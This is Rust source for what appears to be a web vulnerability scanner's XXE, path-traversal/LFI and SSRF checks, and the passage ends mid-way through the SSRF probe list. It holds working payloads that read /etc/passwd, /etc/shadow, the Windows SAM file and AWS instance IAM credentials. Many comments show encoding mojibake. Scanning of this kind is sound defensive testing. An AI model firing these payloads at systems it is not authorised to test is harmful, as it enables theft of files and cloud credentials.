use super::*;

pub(super) async fn check_xxe(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Generic XXE payloads Ã¢â‚¬â€ Unix, Windows, SOAP-wrapped
    let unix_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]><r>&f;</r>";
    let win_payload   = "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///c:/windows/win.ini\">]><r>&f;</r>";
    let soap_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]>\
<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\">\
<soapenv:Body><r>&f;</r></soapenv:Body></soapenv:Envelope>";

    let unix_sigs: &[&str] = &[
        "root:x:0:0:",
        "/bin/bash",
        "/bin/sh",
        "nobody:x:",
        "daemon:x:",
    ];
    let win_sigs: &[&str] = &["[fonts]", "[extensions]", "for 16-bit app support"];
    // Error signatures that prove the parser IS processing external entities (blind XXE signal)
    let dtd_error_sigs: &[&str] = &[
        "external entity",
        "dtd not allowed",
        "DOCTYPE is disallowed",
        "access to external",
        "external subset",
        "entity was declared",
        "xerces",
        "xml parse error",
        "xmlexception",
    ];

    // Known XML/SOAP/REST endpoint paths
    let xml_paths = [
        "/api",
        "/api/v1",
        "/api/v2",
        "/api/v3",
        "/soap",
        "/ws",
        "/wsdl",
        "/service",
        "/services",
        "/xml",
        "/rpc",
        "/data",
        "/upload",
        "/import",
        "/parse",
        "/convert",
        "/process",
    ];

    // Build target list: known paths + crawled URLs that look like API endpoints
    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for path in &xml_paths {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }

    for url in crawled_urls {
        let path = url.path().to_lowercase();
        if (path.contains("/api")
            || path.contains("/soap")
            || path.contains("/ws/")
            || path.contains("/rpc")
            || path.contains("/xml")
            || path.contains("/rest")
            || path.contains("/service"))
            && seen.insert(url.to_string())
        {
            targets.push(url.clone());
        }
    }

    // (payload_body, content_type)
    let probes: &[(&str, &str)] = &[
        (unix_payload, "application/xml"),
        (unix_payload, "text/xml"),
        (win_payload, "application/xml"),
        (soap_payload, "application/soap+xml"),
    ];

    'outer: for target in &targets {
        for (payload, content_type) in probes {
            let Ok(resp) = client
                .post(target.clone())
                .header("Content-Type", *content_type)
                .body(*payload)
                .send()
                .await
            else {
                continue;
            };

            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            let body_lower = body.to_lowercase();

            // High confidence: file content visible in response
            for sig in unix_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///etc/passwd".into()),
                        "active probe",
                        format!(
                            "XXE confirmed: /etc/passwd content leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    break 'outer;
                }
            }
            for sig in win_sigs {
                if body_lower.contains(sig) {
                    let idx = body_lower.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///c:/windows/win.ini".into()),
                        "active probe",
                        format!(
                            "XXE confirmed (Windows): win.ini leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    break 'outer;
                }
            }

            // Medium confidence: parser error proves entity processing is enabled
            for sig in dtd_error_sigs {
                if body_lower.contains(sig) {
                    findings.push(finding(
                        rule, target, Some("DTD processing detected".into()), "active probe",
                        format!(
                            "XXE (error-based): XML parser processes external entities Ã¢â‚¬â€ '{sig}' in response. \
Blind XXE via out-of-band channel likely exploitable."
                        ),
                    ));
                    break 'outer;
                }
            }
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ Path Traversal / LFI Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

pub(super) async fn check_path_traversal(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // (payload, "unix"|"win"|"php"|"any")
    let payloads: &[(&str, &str)] = &[
        // Ã¢â€â‚¬Ã¢â€â‚¬ Unix basic Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("../etc/passwd", "unix"),
        ("../../etc/passwd", "unix"),
        ("../../../etc/passwd", "unix"),
        ("../../../../etc/passwd", "unix"),
        ("../../../../../etc/passwd", "unix"),
        ("/etc/passwd", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Single URL-encoding (%2F) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%2F..%2F..%2F..%2Fetc%2Fpasswd", "unix"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "unix"),
        ("%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Double URL-encoding (%252F) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%252F..%252F..%252F..%252Fetc%252Fpasswd", "unix"),
        (
            "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "unix",
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Overlong / Unicode slash bypasses Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", "unix"),
        (
            "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd",
            "unix",
        ),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Path obfuscation Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("....//....//....//....//etc//passwd", "unix"),
        ("..././..././..././..././etc/passwd", "unix"),
        ("....\\//....\\//....\\//etc//passwd", "unix"),
        (".%2e/.%2e/.%2e/.%2e/etc/passwd", "unix"),
        ("%2e./%2e./%2e./%2e./etc/passwd", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Null-byte truncation (extension bypass) Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("../../../../etc/passwd%00", "unix"),
        ("../../../../etc/passwd%00.jpg", "unix"),
        ("../../../../etc/passwd\0.png", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Linux sensitive files Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("../../../../etc/shadow", "unix"),
        ("../../../../etc/hosts", "unix"),
        ("../../../../etc/issue", "unix"),
        ("../../../../proc/self/environ", "unix"),
        ("../../../../proc/self/cmdline", "unix"),
        ("../../../../proc/version", "unix"),
        ("../../../../proc/net/tcp", "unix"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ PHP stream wrappers Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "php://filter/convert.base64-encode/resource=/etc/passwd",
            "php",
        ),
        (
            "php://filter/read=convert.base64-encode/resource=/etc/passwd",
            "php",
        ),
        (
            "php://filter/convert.base64-encode/resource=../../config.php",
            "php",
        ),
        ("expect://id", "php"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Windows basic Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("../../../../windows/win.ini", "win"),
        ("..\\..\\..\\..\\windows\\win.ini", "win"),
        ("..%5C..%5C..%5C..%5Cwindows%5Cwin.ini", "win"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Windows double-encoding Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%255C..%255C..%255C..%255Cwindows%255Cwin.ini", "win"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Windows overlong backslash Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("..%c0%5c..%c0%5c..%c0%5cwindows%c0%5cwin.ini", "win"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Windows absolute paths Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("C:\\windows\\win.ini", "win"),
        ("C:/windows/win.ini", "win"),
        ("C:\\boot.ini", "win"),
        ("..\\..\\..\\..\\boot.ini", "win"),
        // Ã¢â€â‚¬Ã¢â€â‚¬ Windows system files Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        ("../../../../windows/system32/drivers/etc/hosts", "win"),
        ("../../../../windows/system32/config/SAM", "win"),
    ];

    let unix_sigs: &[(&str, &str)] = &[
        ("root:x:0:0:", "unix-passwd"),
        ("root:0:0:", "unix-passwd"),
        ("/bin/bash", "unix-passwd"),
        ("/bin/sh", "unix-passwd"),
        ("nobody:x:", "unix-passwd"),
        ("daemon:x:", "unix-passwd"),
        ("root:$", "unix-shadow"), // /etc/shadow
        ("127.0.0.1\tlocalhost", "unix-hosts"),
        ("DOCUMENT_ROOT=", "environ"),
        ("PWD=/", "environ"),
        ("PATH=/", "environ"),
        ("Linux version ", "proc-version"),
        ("tcp_wrappers", "proc-net"),
    ];
    let win_sigs: &[(&str, &str)] = &[
        ("[fonts]", "win-ini"),
        ("[extensions]", "win-ini"),
        ("[mci extensions]", "win-ini"),
        ("for 16-bit app support", "win-ini"),
        ("[boot loader]", "boot-ini"),
        ("operating systems", "boot-ini"),
    ];
    // PHP base64 filter returns a long base64 blob (>100 chars, only base64 chars)
    let php_b64_re = regex::Regex::new(r"[A-Za-z0-9+/]{60,}={0,2}").expect("regex");

    // File/path-like param names to prioritise
    let file_param_names = [
        "file", "path", "page", "template", "include", "document", "folder", "dir", "load", "read",
        "view", "content", "src", "source", "download", "filename", "filepath", "f", "doc", "name",
        "resource", "module", "cat", "lang", "locale", "layout", "action",
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, v) in &pairs {
            let k_lower = k.to_lowercase();
            if file_param_names.iter().any(|fp| k_lower.contains(fp))
                || v.contains('/')
                || v.contains('\\')
                || v.ends_with(".php")
                || v.ends_with(".html")
                || v.ends_with(".txt")
                || v.ends_with(".tpl")
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }

    append_common_param_cases(&mut cases, base_url, crawled_urls, &file_param_names, 8, 5);
    // Cap at 40 cases to avoid scan timeout
    cases.truncate(40);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for (payload, kind) in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if status == 404 {
                continue;
            }
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]);

            match *kind {
                "unix" | "php" => {
                    for (sig, sig_type) in unix_sigs {
                        if body.contains(sig) {
                            let idx = body.find(sig).unwrap_or(0);
                            let start = idx.saturating_sub(20);
                            let end = (idx + 120).min(body.len());
                            findings.push(finding(
                                rule, &probe_url, Some(probe_key.clone()), "active probe",
                                format!("Path traversal/LFI ({sig_type}) via '{probe_key}={payload}': signature '{sig}' found: ...{}...", sample(&body[start..end], 180)),
                            ));
                            break 'outer;
                        }
                    }
                    // PHP wrapper Ã¢â‚¬â€ long base64 blob in response body
                    if *kind == "php" && status == 200 && php_b64_re.is_match(&body) {
                        findings.push(finding(
                            rule, &probe_url, Some(probe_key.clone()), "active probe",
                            format!("PHP stream wrapper accepted: '{probe_key}={payload}' returned base64-encoded file content (php://filter)"),
                        ));
                        break 'outer;
                    }
                }
                "win" => {
                    let body_lower = body.to_lowercase();
                    for (sig, sig_type) in win_sigs {
                        if body_lower.contains(sig) {
                            let idx = body_lower.find(sig).unwrap_or(0);
                            let start = idx.saturating_sub(20);
                            let end = (idx + 120).min(body.len());
                            findings.push(finding(
                                rule, &probe_url, Some(probe_key.clone()), "active probe",
                                format!("Path traversal/LFI (Windows, {sig_type}) via '{probe_key}={payload}': ...{}...", sample(&body[start..end], 180)),
                            ));
                            break 'outer;
                        }
                    }
                }
                _ => {}
            }
        }
    }

    findings
}

// Ã¢â€â‚¬Ã¢â€â‚¬ SSRF probe Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬

pub(super) async fn check_ssrf(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Params commonly used to fetch remote content
    let ssrf_param_names = [
        "url", "uri", "host", "endpoint", "src", "source", "image", "link", "fetch", "request",
        "load", "target", "api", "proxy", "callback", "webhook", "data", "resource", "feed",
        "dest", "path", "to", "redirect", "return", "next", "site", "ref", "href", "action",
        "import", "upload", "download", "remote",
    ];

    // Ã¢â€â‚¬Ã¢â€â‚¬ SSRF probe table Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
    // (inject_url, label, response_signatures, case_sensitive)
    // Ordered: highest-impact cloud metadata first, then localhost bypasses, then internal services
    let probes: &[(&str, &str, &[&str], bool)] = &[
        // Ã¢â€â‚¬Ã¢â€â‚¬ AWS IMDSv1 Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬Ã¢â€â‚¬
        (
            "http://169.254.169.254/latest/meta-data/",
            "AWS IMDSv1 metadata root",
            &[
                "ami-id",
                "instance-id",
                "security-credentials",
                "iam/",
                "local-ipv4",
                "hostname",
            ],
            false,
        ),
        (
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "AWS IAM credentials",
            &["AccessKeyId", "SecretAccessKey", "Token", "Expiration"],
            true,
        ),
        (
            "http://169.254.169.254/latest/user-data",
            "AWS user-data",
            &["#!/bin", "cloud-init", "Content-Type: multipart"],
            true,
        ),
